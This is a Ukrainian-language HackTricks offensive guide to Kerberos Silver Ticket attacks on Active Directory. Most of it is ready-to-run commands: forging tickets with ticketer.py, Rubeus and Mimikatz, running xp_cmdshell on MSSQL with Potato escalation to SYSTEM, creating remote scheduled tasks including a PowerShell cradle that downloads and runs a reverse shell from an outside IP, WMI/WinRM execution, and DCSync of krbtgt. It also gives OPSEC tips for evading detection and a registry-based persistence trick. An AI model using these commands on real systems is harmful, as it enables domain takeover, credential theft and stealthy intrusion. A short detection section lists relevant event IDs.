# <span class="translation-source-anchor" id="silver-ticket"></span>Квиток Silver Ticket

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="silver-ticket-1"></span>Срібний квиток

Атака **«Срібний квиток»** полягає в експлуатації сервісних квитків у середовищах Active Directory (AD). Цей метод ґрунтується на **отриманні NTLM-хешу облікового запису служби**, наприклад облікового запису комп’ютера, щоб підробити квиток Ticket Granting Service (TGS). За допомогою цього підробленого квитка зловмисник може отримати доступ до певних мережевих служб, **видаючи себе за будь-якого користувача**, зазвичай прагнучи отримати адміністративні привілеї. Наголошується, що використання ключів AES для підроблення квитків безпечніше й менш помітне.<sup>[[1]](#references)[[2]](#references)</sup>

> [!WARNING]
> Срібні квитки менш помітні, ніж золоті, оскільки для них потрібен лише **хеш облікового запису служби**, а не облікового запису krbtgt. Однак їх можна використовувати лише для конкретної цільової служби. Ба більше, достатньо просто викрасти пароль користувача.
Ба більше, якщо ви скомпрометуєте **пароль облікового запису з SPN** , то зможете використати його, щоб створити срібний квиток і видати себе за будь-якого користувача цієї служби.

### <span class="translation-source-anchor" id="modern-kerberos-changes-aes-only-domains"></span>Сучасні зміни Kerberos (домени лише з AES)

- Починаючи з оновлення Windows від **8 листопада 2022 року (KB5021131)** , сервісні квитки за замовчуванням використовують **сеансові ключі AES** , якщо це можливо; підтримку RC4 поступово припиняють. Очікується, що до середини 2026 року на контролерах домену RC4 буде **вимкнено за замовчуванням**, тож покладання на NTLM/RC4-хеші для створення срібних квитків дедалі частіше призводить до помилки `KRB_AP_ERR_MODIFIED`. Завжди отримуйте **ключі AES** (`aes256-cts-hmac-sha1-96` / `aes128-cts-hmac-sha1-96`) цільового облікового запису служби.<sup>[[5]](#references)</sup>
- Якщо для облікового запису служби параметр `msDS-SupportedEncryptionTypes` обмежено AES, підробляти квиток потрібно за допомогою `/aes256` або `-aesKey`; RC4 (`/rc4` або `-nthash`) не працюватиме, навіть якщо у вас є NTLM-хеш.<sup>[[6]](#references)</sup>
- gMSA та облікові записи комп’ютерів змінюються кожні 30 днів; перш ніж підробляти квиток, отримайте **поточний ключ AES** із LSASS, Secretsdump/NTDS або DCsync.
- OPSEC: у засобах стандартний термін дії квитка часто становить **10 років**; задавайте реалістичну тривалість (наприклад, `-duration 600` хвилин), щоб не привертати увагу аномальним терміном дії.<sup>[[6]](#references)</sup>

Для створення квитків використовують різні засоби залежно від операційної системи:

### <span class="translation-source-anchor" id="on-linux"></span>У Linux

```bash
# Forge with AES instead of RC4 (supports gMSA/machine accounts)
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn <SERVICE_PRINCIPAL_NAME> <USER>
# or read key directly from a keytab (useful when only keytab is obtained)
python ticketer.py -keytab service.keytab -spn <SPN> -domain <DOMAIN> -domain-sid <DOMAIN_SID> <USER>

# shorten validity for stealth
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn cifs/<HOST_FQDN> -duration 480 <USER>

export KRB5CCNAME=/root/impacket-examples/<TICKET_NAME>.ccache
python psexec.py <DOMAIN>/<USER>@<TARGET> -k -no-pass
```

### <span class="translation-source-anchor" id="on-windows"></span>У Windows

```bash
# Using Rubeus to request a service ticket and inject (works when you already have a TGT)
# /ldap option is used to get domain data automatically
rubeus.exe asktgs /user:<USER> [/aes256:<HASH> /aes128:<HASH> /rc4:<HASH>] \
  /domain:<DOMAIN> /ldap /service:cifs/<TARGET_FQDN> /ptt /nowrap /printcmd

# Forging the ticket directly with Mimikatz (silver ticket => /service + /target)
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /aes256:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"
# RC4 still works only if the DC and service accept RC4
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /rc4:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"

# Inject an already forged kirbi
mimikatz.exe "kerberos::ptt <TICKET_FILE>"
.\Rubeus.exe ptt /ticket:<TICKET_FILE>

# Obtain a shell
.\PsExec.exe -accepteula \\<TARGET> cmd
```

Служба CIFS зазначена як поширена ціль для доступу до файлової системи жертви, але для виконання завдань і запитів WMI можна також експлуатувати інші служби, як-от HOST і RPCSS.

### <span class="translation-source-anchor" id="example-mssql-service-mssqlsvc--potato-to-system"></span>Приклад: служба MSSQL (MSSQLSvc) + Potato для отримання SYSTEM

Якщо у вас є NTLM-хеш (або ключ AES) облікового запису, якому належить **зареєстрований точний SPN SQL-служби**, ця служба може прийняти підроблений сервісний квиток. Клас служби та ім’я хоста в квитку мають відповідати фактичному SPN; не припускайте, що в кожній інсталяції використовується `MSSQLSvc/`. Заявлена ідентичність також має бути зіставлена з обліковим записом SQL із дозволами, потрібними для ввімкнення та запуску `xp_cmdshell`. Успішні команди `xp_cmdshell` виконуються від імені облікового запису служби SQL (або налаштованого проксі для користувачів, які не є системними адміністраторами). Перш ніж розглядати окремий шлях Potato, перевірте, чи має цей **маркер процесу** увімкнений привілей `SeImpersonatePrivilege`; сама конфігурація служби або SPN цього не доводить.<sup>[[4]](#references)</sup>

```bash
# Forge a silver ticket for MSSQLSvc (AES example)
python ticketer.py -aesKey <SQLSVC_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn MSSQLSvc/<host.fqdn>:1433 administrator
export KRB5CCNAME=$PWD/administrator.ccache

# Connect to SQL using Kerberos and run commands via xp_cmdshell
impacket-mssqlclient -k -no-pass <DOMAIN>/administrator@<host.fqdn>:1433 \
  -q "EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami'"
```

- Якщо отриманий контекст має SeImpersonatePrivilege (що часто трапляється для облікових записів служб), скористайтеся варіантом Potato, щоб отримати SYSTEM:

```bash
# On the target host (via xp_cmdshell or interactive), run e.g. PrintSpoofer/GodPotato
PrintSpoofer.exe -c "cmd /c whoami"
# or
GodPotato -cmd "cmd /c whoami"
```

Докладніше про зловживання MSSQL і ввімкнення xp_cmdshell:

{{#ref}}
abusing-ad-mssql.md
{{#endref}}

Огляд методів Potato:

{{#ref}}
../windows-local-privilege-escalation/roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="available-services"></span>Доступні служби

| Тип служби                               | Квитки Silver для служб                                                     |
| ------------------------------------------ | -------------------------------------------------------------------------- |
| WMI                                        | <p>ХОСТ</p><p>RPCSS</p>                                                    |
| Віддалене керування PowerShell                        | <p>HOST</p><p>HTTP</p><p>Залежно від ОС також:</p><p>WSMAN</p><p>RPCSS</p> |
| WinRM                                      | <p>HOST</p><p>HTTP</p><p>Іноді можна просто запросити: WINRM</p> |
| Заплановані завдання                            | ХОСТ                                                                       |
| Спільний доступ до файлів Windows, а також psexec            | CIFS                                                                       |
| Операції LDAP, зокрема DCSync           | LDAP                                                                       |
| Засоби адміністрування віддалених серверів Windows | <p>RPCSS</p><p>LDAP</p><p>CIFS</p>                                         |
| Квитки Golden                             | krbtgt                                                                     |

За допомогою **Rubeus** ви можете **запросити всі** ці квитки за допомогою параметра:

- `/altservice:host,RPCSS,http,wsman,cifs,ldap,krbtgt,winrm`

### <span class="translation-source-anchor" id="silver-tickets-event-ids"></span>Ідентифікатори подій для Silver Ticket

- 4624: вхід до облікового запису
- 4634: вихід з облікового запису
- 4672: вхід адміністратора
- **Відсутність попередніх подій 4768/4769 на контролері домену** для того самого клієнта/служби є поширеною ознакою того, що підроблений TGS безпосередньо передається службі.
- Незвично довгий термін дії квитка або неочікуваний тип шифрування (RC4, коли в домені примусово використовується AES) також помітні в даних 4769/4624.

## <span class="translation-source-anchor" id="persistence"></span>Збереження

Щоб комп’ютери не змінювали паролі кожні 30 днів, установіть `HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\DisablePasswordChange = 1` або задайте `HKLM\SYSTEM\CurrentControlSet\Services\NetLogon\Parameters\MaximumPasswordAge` на значення, більше за 30 днів, щоб указати періодичність зміни пароля комп’ютера.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="abusing-service-tickets"></span>Зловживання квитками служб

У наведених нижче прикладах уявімо, що квиток отримано з імітацією облікового запису адміністратора.

### CIFS

За допомогою цього квитка ви зможете отримати доступ до папок `C$` і `ADMIN$` через **SMB** (якщо вони доступні) та копіювати файли в будь-яке місце віддаленої файлової системи, наприклад:

```bash
dir \\vulnerable.computer\C$
dir \\vulnerable.computer\ADMIN$
copy afile.txt \\vulnerable.computer\C$\Windows\Temp
```

Ви також зможете отримати оболонку на хості або виконувати довільні команди за допомогою **psexec**:


{{#ref}}
../lateral-movement/psexec-and-winexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host"></span>ХОСТ

З цим дозволом можна створювати заплановані завдання на віддалених комп’ютерах і виконувати довільні команди:

```bash
#Check you have permissions to use schtasks over a remote server
schtasks /S some.vuln.pc
#Create scheduled task, first for exe execution, second for powershell reverse shell download
schtasks /create /S some.vuln.pc /SC weekly /RU "NT Authority\System" /TN "SomeTaskName" /TR "C:\path\to\executable.exe"
schtasks /create /S some.vuln.pc /SC Weekly /RU "NT Authority\SYSTEM" /TN "SomeTaskName" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1''')'"
#Check it was successfully created
schtasks /query /S some.vuln.pc
#Run created schtask now
schtasks /Run /S mcorp-dc.moneycorp.local /TN "SomeTaskName"
```

### <span class="translation-source-anchor" id="host--rpcss"></span>ХОСТ + RPCSS

За допомогою цих квитків можна **виконувати WMI у системі-жертві**:

```bash
#Check you have enough privileges
Invoke-WmiMethod -class win32_operatingsystem -ComputerName remote.computer.local
#Execute code
Invoke-WmiMethod win32_process -ComputerName $Computer -name create -argumentlist "$RunCommand"

#You can also use wmic
wmic remote.computer.local list full /format:list
```

**Докладніше про wmiexec** читайте на цій сторінці:


{{#ref}}
../lateral-movement/wmiexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host--wsman-winrm"></span>ХОСТ + WSMAN (WINRM)

Маючи доступ до комп’ютера через winrm, ви можете **отримати до нього доступ** і навіть запустити PowerShell:

```bash
New-PSSession -Name PSC -ComputerName the.computer.name; Enter-PSSession PSC
```

На цій сторінці описано **інші способи підключення до віддаленого хоста через winrm**:


{{#ref}}
../lateral-movement/winrm.md
{{#endref}}

> [!WARNING]
> Зверніть увагу: щоб отримати доступ до віддаленого комп’ютера, **winrm має бути активним і прослуховувати з’єднання** .

### LDAP

З цим привілеєм ви можете дампити базу даних DC за допомогою **DCSync**:

```
mimikatz(commandline) # lsadump::dcsync /dc:pcdc.domain.local /domain:domain.local /user:krbtgt
```

**Докладніше про DCSync** на цій сторінці:


{{#ref}}
dcsync.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Kerberos: срібні квитки — ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-silver-tickets)
- [2] [Kerberos (II): Як атакувати Kerberos? — Tarlogic](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [3] [Процес керування паролем облікового запису комп’ютера — Технічна спільнота Microsoft](https://techcommunity.microsoft.com/blog/askds/machine-account-password-process/396027)
- [4] [HTB Sendai – 0xdf: Silver Ticket + шлях Potato](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [5] [Посилення безпеки Kerberos і виведення RC4 з ужитку](https://support.microsoft.com/en-us/topic/kb5021131-how-to-manage-the-kerberos-protocol-changes-related-to-cve-2022-37966-fd837ac3-cdec-4e76-a6ec-86e67501407d)
- [6] [Поточні параметри Impacket ticketer.py (AES/keytab/тривалість)](https://kb.offsec.nl/tools/framework/impacket/ticketer-py/)

{{#include ../../banners/hacktricks-training.md}}
